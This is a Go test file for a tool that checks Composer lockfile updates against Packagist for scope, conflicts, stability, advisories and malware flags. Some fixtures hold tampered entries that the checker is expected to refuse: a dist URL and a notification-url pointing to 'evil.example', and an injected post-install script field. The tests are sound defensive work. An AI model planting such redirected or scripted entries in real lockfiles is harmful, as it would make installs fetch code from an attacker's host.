		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "b/b", "^1.0", "l/lib", "^2.0"), req("t/test", "*"))
		w.a().require = map[string]string{"php": ">=8.0"}
		w.after = without(w.after, "b/b")
		w.wantUnexplained("b/b, which composer.json requires itself")
	})
	t.Run("a package added while composer.json names repositories", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = phpManifest(`"repositories":[{"type":"vcs","url":"https://git.example/x.git"}]`)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0"}
		w.after = append(w.after, cp("c/c", "1.1.0"))
		w.wantUnexplained("adds c/c, and composer.json names repositories")
	})
	t.Run("repositories that only disable Packagist are none", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = phpManifest(`"repositories":[{"packagist.org":false}]`)
		pkgIn(w.after, "b/b").version = "1.2.1"
		w.wantAccepted()
	})
	t.Run("repositories do not matter when nothing is added", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = phpManifest(`"repositories":[{"type":"vcs","url":"https://git.example/x.git"}]`)
		w.wantAccepted()
	})
	for _, c := range []struct {
		name, version, detail string
	}{
		{"a pre-release", "1.3.0-beta1", "1.3.0-beta1, which is not a plain release"},
		{"a release candidate", "1.3.0-RC2", "which is not a plain release"},
		{"a patch release", "1.2.1-p1", "which is not a plain release"},
		{"a patch release written pl", "1.2.1-pl2", "which is not a plain release"},
		{"a branch", "dev-main", "which is not a higher version"},
		{"a numeric branch", "1.x-dev", "which is not a plain release"},
		{"a version with a stability suffix in upper case", "1.3.0-ALPHA", "which is not a plain release"},
	} {
		t.Run(c.name+" brought in", func(t *testing.T) {
			w := newCkWorld(t)
			pkgIn(w.after, "b/b").version = c.version
			w.wantUnexplained(c.detail)
		})
	}
	t.Run("a pre-release as the target", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().version = "1.0.2-beta1"
		w.targets[0][2] = "1.0.2-beta1"
		w.wantUnexplained("1.0.2-beta1, which is not a plain release")
	})
	t.Run("a pre-release added", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0@beta"}
		w.after = append(w.after, cp("c/c", "1.0.0-beta1"))
		w.wantUnexplained("c/c 1.0.0-beta1, which is not a plain release")
	})
}

func TestCheckComposerUpdateScope(t *testing.T) {
	t.Run("a change outside the scope", func(t *testing.T) {
		// x/x is needed by l/lib, which nothing of the targets depends on.
		w := newCkWorld(t)
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			pkgIn(*list, "l/lib").require = map[string]string{"x/x": "^1.0"}
		}
		w.before = append(w.before, cp("x/x", "1.0.0"))
		w.after = append(w.after, cp("x/x", "1.0.1"))
		w.wantUnexplained("x/x, which is not among what the packages it was for depend on")
	})
	t.Run("a package outside the scope that was removed", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.before, "l/lib").require = map[string]string{"x/x": "^1.0"}
		pkgIn(w.after, "l/lib").require = map[string]string{}
		w.before = append(w.before, cp("x/x", "1.0.0"))
		w.wantUnexplained("x/x, which is not among what the packages it was for depend on")
	})
	t.Run("the scope is not extended through an entry that is not Packagist's", func(t *testing.T) {
		// a/a needs b/b, which is an outside entry that needs c/c; c/c moves.
		w := newCkWorld(t)
		w.outside["b/b"] = true
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			pkgIn(*list, "b/b").require = map[string]string{"c/c": "^1.0"}
		}
		w.before = append(w.before, cp("c/c", "1.0.0"))
		w.after = append(w.after, cp("c/c", "1.0.1"))
		w.wantUnexplained("c/c, which is not among what the packages it was for depend on")
	})
	t.Run("the scope is extended through an entry that is Packagist's", func(t *testing.T) {
		w := newCkWorld(t)
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			pkgIn(*list, "b/b").require = map[string]string{"c/c": "^1.0"}
		}
		w.before = append(w.before, cp("c/c", "1.0.0"))
		w.after = append(w.after, cp("c/c", "1.0.1"))
		ch := w.wantAccepted()
		if len(ch.Others) != 1 || ch.Others[0].Name != "c/c" {
			t.Errorf("change = %s", changeText(ch))
		}
	})
	t.Run("the scope is not extended through a requirement that two packages supply", func(t *testing.T) {
		// a/a needs q/q, which q/q and r/r (which provides it) both supply.
		w := newCkWorld(t)
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			pkgIn(*list, "a/a").require = map[string]string{"php": ">=8.0", "q/q": "^1.0"}
			*list = without(*list, "b/b")
		}
		w.before = append(w.before, cp("q/q", "1.0.0"), cp("r/r", "1.0.0").prov("q/q", "1.0.0"))
		w.after = append(w.after, cp("q/q", "1.0.1"), cp("r/r", "1.0.0").prov("q/q", "1.0.0"))
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "r/r", "^1.0"), req("t/test", "*"))
		w.wantUnexplained("q/q, which is not among what the packages it was for depend on")
	})
	t.Run("a package that is a target twice over is not outside the scope", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.after, "b/b").version = "1.2.1"
		w.targets = append(w.targets, [3]string{"b/b", "1.2.0", "1.2.1"})
		ch := w.wantAccepted()
		if len(ch.Targets) != 2 || len(ch.Others) != 0 {
			t.Errorf("change = %s", changeText(ch))
		}
	})
}

func TestCheckComposerUpdateEntriesAgainstPackagist(t *testing.T) {
	t.Run("a changed package whose original entry was not Packagist's", func(t *testing.T) {
		w := newCkWorld(t)
		w.outside["b/b"] = true
		pkgIn(w.after, "b/b").version = "1.2.1"
		w.wantUnexplained("changed b/b, whose entry in the original composer.lock is not shown to come from Packagist")
	})
	t.Run("a removed package whose original entry was not Packagist's", func(t *testing.T) {
		w := newCkWorld(t)
		w.outside["b/b"] = true
		w.a().require = map[string]string{"php": ">=8.0"}
		w.after = without(w.after, "b/b")
		w.wantUnexplained("changed b/b, whose entry in the original composer.lock is not shown")
	})
	t.Run("an entry that is not what Packagist lists", func(t *testing.T) {
		w := newCkWorld(t)
		w.edit["a/a"] = func(f map[string]json.RawMessage) {
			f["dist"] = raw(`{"type":"zip","url":"https://evil.example/a.zip","reference":"r","shasum":""}`)
		}
		w.wantRefused(CategoryManual, ReasonDistributionMismatch, "the entry of a/a 1.0.2 in the updated composer.lock is not the one Packagist leads to: its dist is not")
	})
	t.Run("an entry with a field more", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.after, "b/b").version = "1.2.1"
		w.edit["b/b"] = func(f map[string]json.RawMessage) { f["scripts"] = raw(`{"post-install-cmd":"x"}`) }
		w.wantRefused(CategoryManual, ReasonDistributionMismatch, "has the field scripts")
	})
	t.Run("an entry with a field less", func(t *testing.T) {
		w := newCkWorld(t)
		w.edit["a/a"] = func(f map[string]json.RawMessage) { delete(f, "notification-url") }
		w.wantRefused(CategoryManual, ReasonDistributionMismatch, "lacks the field notification-url")
	})
	t.Run("a version Packagist does not list", func(t *testing.T) {
		w := newCkWorld(t)
		w.unlisted["a/a 1.0.2"] = true
		w.wantRefused(CategoryManual, ReasonDistributionMismatch, "a/a 1.0.2, a version Packagist does not list")
	})
	t.Run("a name Packagist does not have", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0"}
		w.after = append(w.after, cp("c/c", "1.1.0"))
		w.missing["c/c"] = true
		w.wantRefused(CategoryManual, ReasonDistributionMismatch, "c/c, and Packagist has no package of the name")
	})
	t.Run("a lookup that fails in the check", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0"}
		w.after = append(w.after, cp("c/c", "1.1.0"))
		// c/c is not in the original lock, so only the check looks it up.
		ctxFail := w
		ch, fail := ckCheckWithErrors(ctxFail, map[string]error{"c/c": errors.New("503 from the repository")})
		if ch != nil || fail == nil || fail.category != CategoryFailed || fail.reason != ReasonDistributionLookup || !strings.Contains(fail.detail, "the Packagist metadata of c/c") {
			t.Errorf("failure = %+v", fail)
		}
		ch, fail = ckCheckWithErrors(ctxFail, map[string]error{"c/c": fmt.Errorf("x: %w", errPackagistOverLimit)})
		if ch != nil || fail == nil || fail.category != CategoryManual || fail.reason != ReasonRegistryCheckLimit {
			t.Errorf("limit: failure = %+v", fail)
		}
	})
}

// ckCheckWithErrors runs the check of a world whose Packagist fails for the
// names given, after the origins of the original were told.
func ckCheckWithErrors(w *ckWorld, errs map[string]error) (*ComposerLockChange, *updateFailure) {
	w.t.Helper()
	orig := w.lockText(w.before, false)
	res := w.lockText(w.after, true)
	before, err := parseComposerLock([]byte(orig))
	if err != nil {
		w.t.Fatal(err)
	}
	man, err := parseComposerManifest([]byte(w.manifest))
	if err != nil {
		w.t.Fatal(err)
	}
	asm, fail := assembleComposerLock([]byte(orig), before, []byte(res), w.php, "2.11.0")
	if fail != nil {
		w.t.Fatalf("assembly: %+v", fail)
	}
	graph, err := newComposerGraph(before, man)
	if err != nil {
		w.t.Fatal(err)
	}
	idx := &fakePackagist{metas: w.metas(), root: PackagistRoot{NotifyBatch: w.notify}}
	run := newComposerRun()
	origins, fail := composerOrigins(w.ctx, idx, run, graph)
	if fail != nil {
		w.t.Fatalf("origins: %+v", fail)
	}
	idx.errs = errs
	php, _ := parseComposerVersion(w.php)
	var targets []composerUpdateTarget
	for _, tg := range w.targets {
		targets = append(targets, composerUpdateTarget{Name: tg[0], From: tg[1], To: tg[2], Key: tg[0]})
	}
	return checkComposerUpdate(w.ctx, idx, run, composerCheckInput{
		Before: graph, Origins: origins, PluginAPIBefore: before.PluginAPIVersion, Man: man, Assembly: asm, Targets: targets,
		PHP: php, PHPText: w.php, PHPFrom: "image", NotifyBatch: w.notify, Now: w.now,
		ComposerVersion: "2.11.3", PluginAPI: "2.11.0", RuntimeAPI: "2.2.2",
	})
}

func TestComposerEntryDiffersIgnoresTheNotificationURLOfTheRelease(t *testing.T) {
	rel := realRelease(t, "3.6.0")
	rel.fields = copyFields(rel.fields)
	rel.fields["notification-url"] = raw(`"https://evil.example/downloads/"`)
	// With the address of the root file, that is what the entry holds.
	f := lockFieldsOf(t, rel, "https://packagist.org/downloads/")
	if got, err := composerEntryDiffers(valueOf(t, f), rel, "https://packagist.org/downloads/"); err != nil || got != "" {
		t.Errorf("with an address: %q %v", got, err)
	}
	f["notification-url"] = raw(`"https://evil.example/downloads/"`)
	if got, _ := composerEntryDiffers(valueOf(t, f), rel, "https://packagist.org/downloads/"); !strings.Contains(got, "its notification-url is not") {
		t.Errorf("the release's own address: %q", got)
	}
	// When the root file gives none the entry has none.
	delete(f, "notification-url")
	if got, err := composerEntryDiffers(valueOf(t, f), rel, ""); err != nil || got != "" {
		t.Errorf("without an address: %q %v", got, err)
	}
	f["notification-url"] = raw(`"https://evil.example/downloads/"`)
	if got, _ := composerEntryDiffers(valueOf(t, f), rel, ""); !strings.Contains(got, "has the field notification-url") {
		t.Errorf("the release's own address, none from the root: %q", got)
	}
}

func copyFields(m map[string]json.RawMessage) map[string]json.RawMessage {
	out := make(map[string]json.RawMessage, len(m))
	for k, v := range m {
		out[k] = v
	}
	return out
}

// --- sections and names ---

func TestCheckComposerUpdateSections(t *testing.T) {
	t.Run("a requirement not met among the packages installed without the development ones", func(t *testing.T) {
		// The new a/a needs a package that only the development packages have.
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "t/test": "*"}
		w.wantUnexplained("does not meet a requirement among the packages installed without the development ones: a/a requires t/test")
	})
	t.Run("an unreached package", func(t *testing.T) {
		// The new a/a no longer needs b/b, which stays in the lock.
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0"}
		w.wantUnexplained("lists b/b among the packages installed without the development ones, but nothing composer.json requires leads to it")
	})
	t.Run("two packages holding one name", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0"}
		w.after = append(w.after, cp("c/c", "1.0.0").repl("b/b", "self.version"))
		w.wantUnexplained("holds two packages that go by the name b/b")
	})
	t.Run("a requirement of a package that is not met", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^2.0"}
		w.wantUnexplained("does not meet a requirement")
	})
	t.Run("a package that has the name of the root package", func(t *testing.T) {
		// The container adds a package named like the project.
		w := newCkWorld(t)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "me/app": "*"}
		w.after = append(w.after, cp("me/app", "1.0.0"))
		// The package is outside what the update was for, which is what the check
		// says first; the lock itself is refused as well (see
		// TestComposerGraphRefusesAPackageNamedLikeTheRootPackage).
		w.wantUnexplained("me/app")
	})
}

func TestComposerGraphRefusesAPackageNamedLikeTheRootPackage(t *testing.T) {
	g := graphFrom(t, phpManifest(), append(phpPackages(), cp("me/app", "1.0.0"))...)
	err := g.checkNames()
	if err == nil || !strings.Contains(err.Error(), "holds the package me/app, which is the name of the root package") {
		t.Errorf("err = %v", err)
	}
	// A package of another case is the same name.
	if err := graphFrom(t, composerJSONText("Me/App", req("php", ">=8.1"), nil), cp("me/app", "1.0.0")).checkNames(); err == nil {
		t.Error("a root package of another case is not the same name")
	}
	if err := graphFrom(t, phpManifest(), phpPackages()...).checkNames(); err != nil {
		t.Errorf("a lock without such a package: %v", err)
	}
}

func TestCheckComposerUpdateAPackageEnteringProduction(t *testing.T) {
	// p/p provides psr/x. composer.json requires psr/x for production, and
	// q/q (production) and p/p (development, before) both provide it.
	manifest := composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "psr/x", "^1"), req("t/test", "*"))
	build := func(t *testing.T, otherProvider bool) *ckWorld {
		w := newCkWorld(t)
		w.manifest = manifest
		w.before = append(w.before, cp("p/p", "1.0.0").prov("psr/x", "1.0.0").asDev())
		w.after = append(w.after, cp("p/p", "1.0.1").prov("psr/x", "1.0.0"))
		if otherProvider {
			w.before = append(w.before, cp("q/q", "1.0.0").prov("psr/x", "1.0.0"))
			w.after = append(w.after, cp("q/q", "1.0.0").prov("psr/x", "1.0.0"))
		}
		w.targets = [][3]string{{"a/a", "1.0.0", "1.0.2"}, {"p/p", "1.0.0", "1.0.1"}}
		return w
	}
	t.Run("the only provider of a required name enters", func(t *testing.T) {
		w := build(t, false)
		ch := w.wantAccepted()
		if len(ch.Targets) != 2 {
			t.Errorf("change = %s", changeText(ch))
		}
	})
	t.Run("a second provider among the production packages", func(t *testing.T) {
		w := build(t, true)
		w.wantUnexplained("places p/p among the packages installed without the development ones, and nothing composer.json requires is shown to lead to it")
	})
	t.Run("a second provider among the development packages", func(t *testing.T) {
		// p/p is the only provider of psr/x in production after the update,
		// but a development package provides the name too.
		w := build(t, false)
		w.before = append(w.before, cp("q/q", "1.0.0").prov("psr/x", "1.0.0").asDev())
		w.after = append(w.after, cp("q/q", "1.0.0").prov("psr/x", "1.0.0").asDev())
		w.wantUnexplained("places p/p among the packages installed without the development ones")
	})
}

// --- requirements that cannot be told to be met ---

func TestCheckComposerUpdateRequirementsThatCannotBeTold(t *testing.T) {
	t.Run("one that existed unchanged before", func(t *testing.T) {
		// l/lib needs z/z, which is locked at a branch: whether it meets the
		// requirement cannot be told, before or after.
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "z/z", "dev-main"), req("t/test", "*"))
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			pkgIn(*list, "l/lib").require = map[string]string{"z/z": "^1.0"}
			*list = append(*list, cp("z/z", "dev-main"))
		}
		w.wantAccepted()
	})
	t.Run("one the update brings in", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "z/z", "dev-main"), req("t/test", "*"))
		w.before = append(w.before, cp("z/z", "dev-main"))
		w.after = append(w.after, cp("z/z", "dev-main"))
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "z/z": "^1.0"}
		w.wantUnexplained("a/a 1.0.2 requires z/z ^1.0, and whether what the lock holds for it meets it cannot be told")
	})
	t.Run("one of the same package at a version the update moved", func(t *testing.T) {
		// The requirement is a/a's, which moved: its key is a new one.
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "z/z", "dev-main"), req("t/test", "*"))
		w.before = append(w.before, cp("z/z", "dev-main"))
		w.after = append(w.after, cp("z/z", "dev-main"))
		w.before[0].require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "z/z": "^1.0"}
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "z/z": "^1.0"}
		w.wantUnexplained("a/a 1.0.2 requires z/z ^1.0")
	})
	// The root package as the supplier of a name a package requires.
	rootManifest := func(members ...string) string {
		return composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0"), req("t/test", "*"), members...)
	}
	t.Run("the root package with a version that meets it", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = rootManifest(`"version":"1.5.0"`)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "me/app": "^1.0"}
		w.wantAccepted()
	})
	t.Run("the root package with a version that does not meet it", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = rootManifest(`"version":"1.5.0"`)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "me/app": "^2.0"}
		w.wantUnexplained("does not meet a requirement")
	})
	t.Run("the root package without a version, brought in", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = rootManifest()
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "me/app": "^1.0"}
		w.wantUnexplained("a/a 1.0.2 requires me/app ^1.0, and whether what the lock holds for it meets it cannot be told")
	})
	t.Run("the root package without a version, there before from a package that stays", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = rootManifest()
		pkgIn(w.before, "l/lib").require = map[string]string{"me/app": "^1.0"}
		pkgIn(w.after, "l/lib").require = map[string]string{"me/app": "^1.0"}
		w.wantAccepted()
	})
	t.Run("the root package alone after, another supplier before", func(t *testing.T) {
		// q/q provides me/app for l/lib before; the update takes q/q away,
		// and only the root package is left, with no version.
		w := newCkWorld(t)
		w.manifest = rootManifest()
		pkgIn(w.before, "l/lib").require = map[string]string{"me/app": "^1.0"}
		pkgIn(w.after, "l/lib").require = map[string]string{"me/app": "^1.0"}
		w.before = append(w.before, cp("q/q", "1.0.0").prov("me/app", "1.0.0"))
		w.before[0].require["q/q"] = "^1.0"
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0"}
		w.wantUnexplained("l/lib")
	})
}

// --- conflicts ---

func TestCheckComposerUpdateConflicts(t *testing.T) {
	t.Run("a judged conflict the update brings in", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().conflict = map[string]string{"b/b": "<2"}
		w.wantUnexplained("a/a 1.0.2 conflicts with b/b <2, and the lock holds b/b 1.2.0")
	})
	t.Run("a judged conflict between packages the update left as they were", func(t *testing.T) {
		// A conflict that applies is refused after the update whether it
		// existed before or not.
		w := newCkWorld(t)
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			pkgIn(*list, "l/lib").conflict = map[string]string{"b/b": "<2"}
		}
		w.wantUnexplained("l/lib v2.1.0 conflicts with b/b <2, and the lock holds b/b 1.2.0")
	})
	t.Run("an unjudged conflict the update brings in", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "z/z", "dev-main"), req("t/test", "*"))
		w.before = append(w.before, cp("z/z", "dev-main"))
		w.after = append(w.after, cp("z/z", "dev-main"))
		w.a().conflict = map[string]string{"z/z": "<2"}
		w.wantUnexplained("a/a 1.0.2 conflicts with z/z <2, and the lock holds z/z dev-main, and whether the conflict applies cannot be told")
	})
	t.Run("an unjudged conflict between packages the update left as they were", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "z/z", "dev-main"), req("t/test", "*"))
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			*list = append(*list, cp("z/z", "dev-main"))
			pkgIn(*list, "l/lib").conflict = map[string]string{"z/z": "<2"}
		}
		w.wantAccepted()
	})
	t.Run("a conflict with the root package", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0"), req("t/test", "*"), `"version":"1.5.0"`)
		w.a().conflict = map[string]string{"me/app": "<2"}
		w.wantUnexplained("a/a 1.0.2 conflicts with me/app <2, and the lock holds the root package")
	})
	t.Run("a conflict with the root package that has no version", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().conflict = map[string]string{"me/app": "<2"}
		w.wantUnexplained("a/a 1.0.2 conflicts with me/app <2, and the lock holds the root package, and whether the conflict applies cannot be told")
	})
	t.Run("a conflict that does not apply", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().conflict = map[string]string{"b/b": "<1.0"}
		w.wantAccepted()
	})
	t.Run("a conflict with a name a package replaces", func(t *testing.T) {
		w := newCkWorld(t)
		w.a().conflict = map[string]string{"old/name": "*"}
		w.before = append(w.before, cp("c/c", "1.0.0").repl("old/name", "self.version"))
		w.after = append(w.after, cp("c/c", "1.0.0").repl("old/name", "self.version"))
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "c/c", "^1.0"), req("t/test", "*"))
		w.wantUnexplained("a/a 1.0.2 conflicts with old/name *, and the lock holds c/c 1.0.0")
	})
	t.Run("the root package provides a name that an unchanged package conflicts with", func(t *testing.T) {
		// composer.json provides psr/x at 1.0.0; l/lib, which the update
		// leaves alone, conflicts with psr/x below 2.
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0"), req("t/test", "*"), `"provide":{"psr/x":"1.0.0"}`)
		for _, list := range []*[]*cpkg{&w.before, &w.after} {
			pkgIn(*list, "l/lib").conflict = map[string]string{"psr/x": "<2"}
		}
		w.wantUnexplained("l/lib v2.1.0 conflicts with psr/x <2, and the lock holds the root package")
	})
}

func TestComposerUpdateRefusesALockThatHoldsAConflictBeforeAContainerRuns(t *testing.T) {
	// The plan saw a lock without a conflict; the files the update reads have
	// one (the blob the plan recorded is the one it is given).
	f := newAFlow(t, nil)
	p, extra := aProject()
	pkgIn(p.pkgs, "l/lib").conflict = map[string]string{"b/b": "<2"}
	f.idx.metas = phpMetaFor(p.pkgs, extra)
	lock := p.files(t)["composer.lock"]
	f.gh.files["ex/app/svc/composer.lock"] = lock
	for i, sf := range f.item.Source.Files {
		if sf.Path == "svc/composer.lock" {
			f.item.Source.Files[i].BlobSHA = blobOf(lock)
		}
	}
	it := f.run()
	if it.Category != CategoryManual || it.Reason != ReasonUnsupportedLockfile || !strings.Contains(it.Detail, "composer.lock holds packages that conflict: l/lib v2.1.0 conflicts with b/b <2, and the lock holds b/b 1.2.0") {
		t.Fatalf("item = %s %s (%s)", it.Category, it.Reason, it.Detail)
	}
	if work := f.cfg.Work.(*fakeWork); work.calls != 0 {
		t.Errorf("%d containers ran", work.calls)
	}
}

// --- an added package that composer.json requires itself ---

func TestCheckComposerUpdateAnAddedPackageThatComposerJSONRequires(t *testing.T) {
	// composer.json requires x/x, which another package provides before the
	// update; the container adds the real x/x.
	w := newCkWorld(t)
	w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "x/x", "^1.0"), req("t/test", "*"))
	w.before = append(w.before, cp("y/y", "1.0.0").prov("x/x", "1.0.0"))
	w.after = append(w.after, cp("y/y", "1.0.0").prov("x/x", "1.0.0"), cp("x/x", "1.0.1"))
	w.wantUnexplained("changed x/x, which composer.json requires itself")
}

func TestComposerNamesThatAreTooLongAreRefusedWhenAFileIsRead(t *testing.T) {
	long := strings.Repeat("a", 120) + "/" + strings.Repeat("b", 120)
	over := strings.Repeat("c", 100) + "/" + strings.Repeat("d", 101)
	if len(over) != 202 {
		t.Fatal(len(over))
	}
	for name, lock := range map[string]string{
		"a package":                  composerLockText(cp("a/a", "1.0.0"), cp(long, "1.0.0")),
		"a requirement of a package": composerLockText(cp("a/a", "1.0.0").req(over, "*")),
		"a conflict of a package":    composerLockText(cp("a/a", "1.0.0").conf(over, "*")),
		"a name a package replaces":  composerLockText(cp("a/a", "1.0.0").repl(over, "*")),
	} {
		if _, err := parseComposerLock([]byte(lock)); err == nil {
			t.Errorf("%s: the lock is read", name)
		}
	}
	if _, err := parseComposerManifest([]byte(composerJSONText("me/app", req("a/a", "^1", over, "*"), nil))); err == nil {
		t.Error("a requirement of composer.json with a long name is read")
	}
	if _, err := parseComposerManifest([]byte(composerJSONText("me/app", req("a/a", "^1"), req(over, "*")))); err == nil {
		t.Error("a development requirement of composer.json with a long name is read")
	}
}

func TestComposerConstraintsThatAreTooLongAreRefusedWhenAFileIsRead(t *testing.T) {
	long := strings.Repeat("1", maxComposerConstraintLen+1)
	terms := strings.Repeat("1|", maxComposerConstraintTerms) + "1"
	for name, c := range map[string]string{"too long": long, "of too many terms": terms} {
		if _, err := parseComposerManifest([]byte(composerJSONText("me/app", req("a/a", c), nil))); err == nil || !strings.Contains(err.Error(), "constraint too long to be read") {
			t.Errorf("composer.json, %s: %v", name, err)
		}
		if _, err := parseComposerLock([]byte(composerLockText(cp("a/a", "1.0.0").req("b/b", c)))); err == nil || !strings.Contains(err.Error(), "constraint too long to be read") {
			t.Errorf("composer.lock, %s: %v", name, err)
		}
	}
	// What is at the limit is read.
	if _, err := parseComposerLock([]byte(composerLockText(cp("a/a", "1.0.0").req("b/b", strings.Repeat("1", maxComposerConstraintLen))))); err != nil {
		t.Errorf("at the limit: %v", err)
	}
}

func TestAssembleComposerLockRefusesAConstraintThatIsTooLongInAnEntryThatStays(t *testing.T) {
	terms := strings.Repeat("1.0.0 || ", 513) + "1.0.0"
	a1, a2 := lockEntry("a/a", "1.0.0"), lockEntry("a/a", "1.0.2")
	b1 := lockEntry("b/b", "1.0.0")
	b1Wide := lockEntry("b/b", "1.0.0", `"require": {"c/c": "`+terms+`"}`)
	orig := lockSpec{prod: []string{a1, b1}}
	got, fail := assembleOf(t, orig.text(), lockSpec{prod: []string{a2, b1Wide}, overrides: jobOverrides}.text())
	wantAssemblyRefused(t, got, fail, CategoryManual, ReasonOutputFilesInvalid, "cannot be read")
}

func TestAssembleComposerLockRefusesALongNameInAnEntryThatStays(t *testing.T) {
	over := strings.Repeat("c", 100) + "/" + strings.Repeat("d", 101)
	a1, a2 := lockEntry("a/a", "1.0.0"), lockEntry("a/a", "1.0.2")
	b1 := lockEntry("b/b", "1.0.0")
	b1Long := lockEntry("b/b", "1.0.0", `"require": {"`+over+`": "*"}`)
	orig := lockSpec{prod: []string{a1, b1}}
	got, fail := assembleOf(t, orig.text(), lockSpec{prod: []string{a2, b1Long}, overrides: jobOverrides}.text())
	wantAssemblyRefused(t, got, fail, CategoryManual, ReasonOutputFilesInvalid, "cannot be read")
}

// --- what is checked of each version ---

func TestCheckComposerUpdateVersionsOfThePackagesBroughtIn(t *testing.T) {
	adv := func(id, affected string) func(w *ckWorld) {
		return func(w *ckWorld) { w.adv["a/a"] = []PackagistAdvisory{{ID: id, Affected: affected}} }
	}
	a2 := func(kv ...string) func(w *ckWorld) {
		return func(w *ckWorld) { w.a().require = pairs(map[string]string{"php": ">=8.0", "b/b": "^1.0"}, kv) }
	}
	aConflict := func(kv ...string) func(w *ckWorld) {
		return func(w *ckWorld) { w.a().conflict = pairs(nil, kv) }
	}
	for _, c := range []struct {
		name   string
		mutate func(w *ckWorld)
		// want is "" for an update that is accepted.
		category Category
		reason   Reason
		detail   string
	}{
		{"a security advisory of the version", adv("PKSA-1", ">=1.0.1,<1.1"), CategoryManual, ReasonUnexplainedDiff, "which the security advisory PKSA-1 of Packagist affects"},
		{"a security advisory of other versions", adv("PKSA-1", "<1.0.2"), "", "", ""},
		{"an advisory with a range that cannot be read", adv("PKSA-2", "not a range!!"), CategoryManual, ReasonUnexplainedDiff, "has a range that cannot be read"},
		{"a malware flag on every version", func(w *ckWorld) { w.malware = PackagistMalware{"a/a": "*"} }, CategoryManual, ReasonUnexplainedDiff, "which Packagist has flagged as malware"},
		{"a malware flag on the version", func(w *ckWorld) { w.malware = PackagistMalware{"a/a": "1.0.1|1.0.2"} }, CategoryManual, ReasonUnexplainedDiff, "flagged as malware"},
		{"a malware flag on another version", func(w *ckWorld) { w.malware = PackagistMalware{"a/a": "1.0.1"} }, "", "", ""},
		{"a malware flag that cannot be read", func(w *ckWorld) { w.malware = PackagistMalware{"a/a": "1.0.1|junk!!"} }, CategoryManual, ReasonUnexplainedDiff, "cannot be read"},
		{"a PHP the project does not have", a2("php", ">=8.4"), CategoryManual, ReasonUnexplainedDiff, "the PHP of the project is 8.3.12 (from image)"},
		{"a PHP the project has", a2("php", "^8.2"), "", "", ""},
		{"a conflict with the PHP of the project", aConflict("php", ">=8.3"), CategoryManual, ReasonUnexplainedDiff, "does not fit"},
		{"a conflict with another PHP", aConflict("php", ">=8.4"), "", "", ""},
		{"php-64bit newly required", a2("php-64bit", "*"), CategoryManual, ReasonComposerFixPHPUnsatisfied, "which requires php-64bit"},
		{"hhvm newly required", a2("hhvm", "*"), CategoryManual, ReasonComposerFixPHPUnsatisfied, "which requires hhvm"},
		{"composer-plugin-api that the Composer has", a2("composer-plugin-api", "^2.0"), "", "", ""},
